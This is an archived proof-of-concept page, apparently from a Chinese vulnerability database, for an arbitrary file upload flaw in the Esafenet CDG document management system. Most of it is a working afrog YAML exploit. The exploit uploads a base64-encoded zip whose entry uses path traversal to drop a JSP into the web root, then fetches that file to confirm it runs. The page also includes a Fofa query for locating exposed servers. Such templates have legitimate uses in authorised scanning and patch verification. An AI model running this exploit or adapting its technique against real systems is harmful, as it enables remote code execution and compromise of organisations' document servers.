---
title: 'esafenet-cdgserver3-hiddenwatermark-fileupload: 亿赛通电子文档管理系统-hiddenWatermark任意文件上传'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 亿赛通电子文档管理系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/esafenet-cdgserver3-hiddenwatermark-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/9sg1HNtUGJXR0yc0DXOqAU1Tm0Gim8eeZPVwv9TSsoGWGxgy-Jl2vwaV15zxwq_3DTtyNtW8-8ZG3pqXsLol3UE0D8ZU4wkMZHZ44WBhcAXNelbD6YnbB7JOT5KMBl608NGHq85AIyfVQwiBAboAbZMsdlOC4ihT_VtFLAZJoXrdqAFO
references:
- https://cn-sec.com/archives/2446019.html
- https://github.com/zan8in/pocwiki/blob/main/%E4%BA%BF%E8%B5%9B%E9%80%9A%E7%94%B5%E5%AD%90%E6%96%87%E6%A1%A3%E5%AE%89%E5%85%A8%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FhiddenWatermark%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://github.com/zan8in/afrog/issues/114
- https://blog.csdn.net/m0_59598029/article/details/138845188
- https://www.cnblogs.com/fuchangjiang/p/17718515.html
- https://ddpoc.com/DVB-2024-6613.html
- https://blog.csdn.net/2401_84904969/article/details/138756246
---

# esafenet-cdgserver3-hiddenwatermark-fileupload: 亿赛通电子文档管理系统-hiddenWatermark任意文件上传

> 数据来源：[BiuPoC](https://poc.biu.life/ti/9sg1HNtUGJXR0yc0DXOqAU1Tm0Gim8eeZPVwv9TSsoGWGxgy-Jl2vwaV15zxwq_3DTtyNtW8-8ZG3pqXsLol3UE0D8ZU4wkMZHZ44WBhcAXNelbD6YnbB7JOT5KMBl608NGHq85AIyfVQwiBAboAbZMsdlOC4ihT_VtFLAZJoXrdqAFO) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：亿赛通电子文档管理系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

亿赛通电子文档管理系统-hiddenWatermark任意文件上传Fofa: app="亿赛通-电子文档安全管理系统" && cert!="www.esafenet.com" && header="JSESSIONID=" && body="<title>Title</title>"

## PoC

```yaml
id: esafenet-cdgserver3-hiddenwatermark-fileupload

info:
  name: 亿赛通电子文档管理系统-hiddenWatermark任意文件上传
  author: zan8in
  severity: critical
  verified: true
  description: |-
    亿赛通电子文档管理系统-hiddenWatermark任意文件上传
    Fofa: app="亿赛通-电子文档安全管理系统" && cert!="www.esafenet.com" && header="JSESSIONID=" && body="<title>Title</title>"
  reference:
    - https://mp.weixin.qq.com/s/BVNDai7H7DPNb5OwNxOgrg
    - https://mp.weixin.qq.com/s/4wdjNc1VWSFzPLxgL419hg
  tags: esafenet,fileupload
  created: 2024/01/31
set:
  rboundary: randomLowercase(8)
  randstr: randomLowercase(6)
  payload: base64Decode("UEsDBBQAAAAIAAAAIQBIvgxRXQAAAGIAAAAZAAAALi4vLi4vLi4vanMvYXRmZXJzb3RnLmpzcLNRzS8t0Ssoyswr0TA21jIz07TOSy1XyEosS9TLzNdzy8xJ1UgsKMjJTE4syczP00tPLQlKTcwJSCzJ0ChKLSxNLS4BiQWnFpXlpJaAhTU1NfVSUoG8VA1Na1U7AFBLAwQUAAAACAAAACEAxk44h0kAAABnAAAAFgAAAHRoZW1lL3RoZW1lL3RoZW1lMS54bWyzUdTVrVZyy8xJ9UvMTVWyUkpMTFTSAQsEZ1aBBIyMjIACocWpRXAVQL5LakFiUUlual4JTASkwtMFxivJBKs1NDJWqtXVtQMAUEsBAhQAFAAAAAgAAAAhAEi+DFFdAAAAYgAAABkAAAAAAAAAAAAAAIABAAAAAC4uLy4uLy4uL2pzL2F0ZmVyc290Zy5qc3BQSwECFAAUAAAACAAAACEAxk44h0kAAABnAAAAFgAAAAAAAAAAAAAAgAGUAAAAdGhlbWUvdGhlbWUvdGhlbWUxLnhtbFBLBQYAAAAAAgACAIsAAAARAQAAAAA=")
rules:
  r0:
    request:
      method: POST
      path: /CDGServer3/hiddenWatermark/uploadFile
      headers:
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{rboundary}}
      body: "\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"doc\"; filename=\"ceshi.zip\"\r\n\
        Content-Type: application/zip\r\n\
        \r\n\
        {{payload}}\r\n\
        ------WebKitFormBoundary{{rboundary}}--\r\n\
        "
    expression: response.status == 200
  r1:
    request:
      method: GET
      path: /CDGServer3/js/atfersotg.jsp
    expression: response.status == 200 && response.body.bcontains(b'2178')
expression: r0() && r1() # 详细操作请参考：https://mp.weixin.qq.com/s/BVNDai7H7DPNb5OwNxOgrg
```

独立文件：[`pocs/2025/2025_esafenet-cdgserver3-hiddenwatermark-fileupload-亿赛通电子文档管理系统-hiddenwatermark任意文件上传.yaml`](../../pocs/2025/2025_esafenet-cdgserver3-hiddenwatermark-fileupload-亿赛通电子文档管理系统-hiddenwatermark任意文件上传.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/esafenet-cdgserver3-hiddenwatermark-fileupload.yaml
- https://cn-sec.com/archives/2446019.html
- https://github.com/zan8in/pocwiki/blob/main/%E4%BA%BF%E8%B5%9B%E9%80%9A%E7%94%B5%E5%AD%90%E6%96%87%E6%A1%A3%E5%AE%89%E5%85%A8%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FhiddenWatermark%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://github.com/zan8in/afrog/issues/114
- https://blog.csdn.net/m0_59598029/article/details/138845188
- https://www.cnblogs.com/fuchangjiang/p/17718515.html
- https://ddpoc.com/DVB-2024-6613.html
- https://blog.csdn.net/2401_84904969/article/details/138756246
